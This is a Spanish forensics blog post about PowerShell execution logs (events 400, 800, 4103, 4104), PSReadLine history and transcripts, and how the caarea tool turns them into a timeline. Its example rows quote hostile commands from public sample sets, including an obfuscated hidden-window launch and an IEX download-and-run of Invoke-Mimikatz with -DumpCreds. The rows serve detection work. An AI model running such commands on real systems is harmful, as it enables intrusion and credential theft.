---
layout: post
title: "Registros de ejecución de PowerShell: 400, 800, 4103, 4104 y el historial de consola"
date: 2026-12-20 10:00:00 +0100
category: artifacts
section: execution
order: 130
lang: es
ref: windows-powershell-execution-logs
tags: [windows, powershell, ejecucion, artefactos]
description: "Cómo contrastar los registros del motor, los bloques de script, el historial y las transcripciones."
comments: true
last_modified_at: 2026-12-24 12:00:00 +0100
---

Una orden de una línea puede acabar repartida entre varios eventos 4104. También puedo encontrar el texto en PSReadLine sin una hora individual. Por eso empiezo identificando quién escribió cada registro.

## Dónde está

| Fuente | Fichero | Existe cuando |
|--------|---------|---------------|
| Registro clásico `Windows PowerShell` (proveedor `PowerShell`) | `Windows PowerShell.evtx` | Siempre. 400, 403 y 600 se escriben por defecto |
| `Microsoft-Windows-PowerShell/Operational` | `Microsoft-Windows-PowerShell%4Operational.evtx` | El 4103 necesita module logging; el 4104 necesita script block logging |
| `PowerShellCore/Operational` (PowerShell 7, proveedor `PowerShellCore`) | `PowerShellCore%4Operational.evtx` | PowerShell 7 está instalado |
| Historial de consola (PSReadLine) | `C:\Users\<usuario>\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt` | PSReadLine está presente: por defecto en Windows 10 y posteriores |

Los ficheros de eventos están en `C:\Windows\System32\winevt\Logs\`. Los dos ajustes son GPO bajo *Computer Configuration > Administrative Templates > Windows Components > Windows PowerShell*: **Turn on Module Logging** y **Turn on PowerShell Script Block Logging**.

## Qué registra

| Evento | Registro | Significado | Campos que importan |
|--------|----------|-------------|---------------------|
| 400 | Clásico | Motor arrancado | `HostApplication` (la línea de comandos del proceso anfitrión), `HostVersion`, `EngineVersion` |
| 403 | Clásico | Motor detenido | `HostApplication` |
| 600 | Clásico | Arrancó un proveedor (`Registry`, `Alias`, `FileSystem`...) | `ProviderName`, `HostApplication` |
| 800 | Clásico | Detalle de ejecución de un pipeline. Se escribe con module logging activo | `CommandLine`, `UserId`, `HostName`, `HostApplication` |
| 4103 | Operational | Module logging: cada comando invocado, con el valor de sus parámetros | `Payload`, `ContextInfo` (usuario, aplicación anfitriona, nombre del script, nombre del comando) |
| 4104 | Operational | Script block logging: el texto del código que compila el motor | `ScriptBlockText`, `ScriptBlockId`, `Path`, `MessageNumber`, `MessageTotal` |
| 4100 | Operational | Un error, con su contexto | `Payload`, `ContextInfo` |
| 53504 | Operational | Un proceso de PowerShell arrancó su hilo de escucha IPC | PID del proceso, AppDomain |

Cuatro mecanismos que hay que conocer:

- **El 400 lleva la línea de comandos completa del anfitrión.** `powershell.exe -nop -w hidden -enc ...` aparece en `HostApplication` sin activar nada. Un 400 con `EngineVersion=2.0` en un sistema moderno indica que se pidió el motor de la versión 2 (`powershell -version 2`); ese motor no tiene script block logging.
- **El 4104 registra el código ya decodificado.** Un comando pasado con `-EncodedCommand` queda escrito como texto legible. El código que se construye en ejecución y se lanza con `Invoke-Expression` también se registra, como bloque propio.
- **Los bloques sospechosos se registran aunque script block logging esté desactivado.** Desde PowerShell 5.0, un bloque que contiene términos de una lista interna se escribe como 4104 con nivel Warning.
- **Un script largo se parte.** Varios eventos 4104 comparten un `ScriptBlockId`; `MessageNumber` y `MessageTotal` dan el orden.

`ConsoleHost_history.txt` guarda los comandos tecleados en una consola interactiva, uno por línea, del más antiguo al más reciente. **No tiene fechas.** Por defecto conserva los últimos 4096 comandos. Cada usuario tiene su fichero.

## Lo que escribió el usuario y lo que procesó el motor

Se puede afirmar:

- El código exacto que se ejecutó (4104) y los comandos con el valor de sus parámetros (4103).
- La línea de comandos del proceso que alojó PowerShell (400, 403, 600).
- Que un usuario tecleó un comando en una consola (fichero de historial), y en qué orden.

No se puede afirmar:

- **Cuándo se tecleó una línea del historial.** El fichero tiene una sola fecha: la de su última modificación, que es cuando se escribió la última línea.
- **Que un script no se ejecutó** porque no haya 4104. Los bloques normales solo se registran con el ajuste activo.
- **Que el historial está completo.** Solo cubre consolas interactivas: los scripts, las tareas programadas y las sesiones remotas no escriben en él. Un usuario puede borrar el fichero o ejecutar `Set-PSReadLineOption -HistorySaveStyle SaveNothing`.

Retención: cada canal sobrescribe sus eventos más antiguos al llegar a su tamaño máximo. Script block logging llena rápido el registro Operational. Borrar cualquiera de estos canales deja el evento 104 en el registro System.

## Ejemplo comentado

Filas reales de las colecciones públicas EVTX-to-MITRE-Attack y DeepBlueCLI, tal como las escribe caarea. Columnas mostradas: `timestamp`, `artifact`, `processname`, `pid`, `commandline` (`...` indica texto recortado aquí).

| timestamp | artifact | processname | pid | commandline |
|-----------|----------|-------------|-----|-------------|
| `2021-04-30T20:32:08.883639Z` | `evtx:400` | `PowerShell v5.1.19041.906` | 0 | `powershell.exe -exec bypass -noni -nop -w 1 -C & ( $PshOMe[4]+$PshoME[30]+'X')(( (91 , 78,101 ,116 ...` |
| `2021-01-30T09:13:13.000000Z` | `evtx:800` | `ConsoleHost` | 0 | `Add-Type -AssemblyNAme System.IdentityModel` |
| `2021-01-30T09:13:13.309867Z` | `evtx:powershell:4104` | `PowerShell ScriptBlock` | 3432 | `Add-Type -AssemblyNAme System.IdentityModel` |
| `2017-08-30T16:31:57.382827Z` | `evtx:powershell:4104` | `PowerShell ScriptBlock` | 4196 | `IEX (New-Object Net.WebClient).DownloadString('https://raw.githubusercontent.com/mattifestation/PowerSploit/master/Exfiltration/Invoke-Mimikatz.ps1'); Invoke-Mimikatz -DumpCreds` |

- Fila 1: el registro por defecto, sin más, muestra una ventana oculta (`-w 1`) y código construido a partir de códigos de carácter.
- Las filas 2 y 3 son el mismo comando visto por dos registros. La fila 800 tiene `subject_username` = `OFFSEC\admmig`. La fila 4104 lleva en esa columna el SID de la cuenta, porque el evento solo da el SID.
- Fila 4, con `--hunt`: `hunt = significant`, `hunt_score = 78`, y `hunt_why` empieza por `rule CMD-CRED-DUMP (high)` seguida de `rule CMD-DOWNLOAD (high)`.

Un fichero de historial de tres líneas, con valores inventados (equipo `WS01`, usuario `alice`, fichero modificado a las 09:14:22 UTC):

| timestamp | artifact | subject_username | processname | commandline |
|-----------|----------|------------------|-------------|-------------|
| `2026-03-10T09:14:21.999998Z` | `powershell:history` | `alice` | `whoami` | `whoami /all` |
| `2026-03-10T09:14:21.999999Z` | `powershell:history` | `alice` | `net` | `net user bob /domain` |
| `2026-03-10T09:14:22.000000Z` | `powershell:history` | `alice` | `Invoke-WebRequest` | `Invoke-WebRequest http://198.51.100.20/a.ps1 -OutFile a.ps1` |

Las tres fechas son la del fichero, no la de cada comando. caarea resta un microsegundo por cada línea anterior para que las filas conserven su orden al ordenar. `source_file` termina en `:line 1 of 3 (file time)` para advertirlo.

## Lectura del CSV de CAAREA

Valores de `artifact`: `evtx:400`, `evtx:403`, `evtx:600`, `evtx:800`, `evtx:powershell:4100`, `evtx:powershell:4103`, `evtx:powershell:4104`, `evtx:powershell:53504` y `powershell:history`. Los eventos de PowerShell 7 reciben los mismos valores.

- 400: `processname` = `PowerShell v<HostVersion>`, `commandline` = `HostApplication`.
- 800: `commandline` = la línea de comandos del pipeline, `subject_username` = `UserId`.
- 4103: `processname` = nombre del script o del comando, `commandline` = `Payload`.
- 4104: `processname` = `Path` si el bloque viene de un fichero, `PowerShell ScriptBlock` si no; `commandline` = `ScriptBlockText`. Cada parte de un script partido es una fila.
- Historial: el usuario sale de la carpeta del perfil en la ruta; `processname` es la primera palabra de la línea.

```bash
caarea -d <carpeta> -o timeline.csv --hunt
```

`--hunt` lee estas líneas con las mismas reglas que las líneas de comandos de procesos (comandos codificados, descargas, volcado de credenciales). Más en [CAAREA en dos minutos](/es/tools/caarea-execution/).

## Referencia rápida

| Elemento | Valor |
|----------|-------|
| Por defecto, sin ajustes | 400, 403, 600 (línea de comandos del anfitrión); 4104 de bloques sospechosos |
| Requiere module logging | 4103, 800 |
| Requiere script block logging | 4104 de todos los bloques |
| PowerShell 7 | Proveedor `PowerShellCore`, registro Operational propio |
| Historial | `ConsoleHost_history.txt`, por usuario, sin fechas, solo interactivo |
| Borrado | Evento 104 en System (canales); el historial es un fichero que se puede borrar |
| `artifact` en caarea | `evtx:400`, `evtx:403`, `evtx:600`, `evtx:800`, `evtx:powershell:<id>`, `powershell:history` |

## Cuando hay una transcripción

Busco `PowerShell_transcript.*.txt`. La cabecera distingue usuario y cuenta de ejecución, aplicación anfitriona y PID. Antes de ordenar sus comandos compruebo si el mtime original se conservó. El [lector de transcripciones](/es/artifacts/caarea/windows-transcript/) usa esa referencia para estimar la zona horaria.

**Referencias** · [PowerShell](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.core/about/about_logging_windows) · [Start-Transcript](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.host/start-transcript) · [PSReadLine](https://learn.microsoft.com/en-us/powershell/module/psreadline/about/about_psreadline)
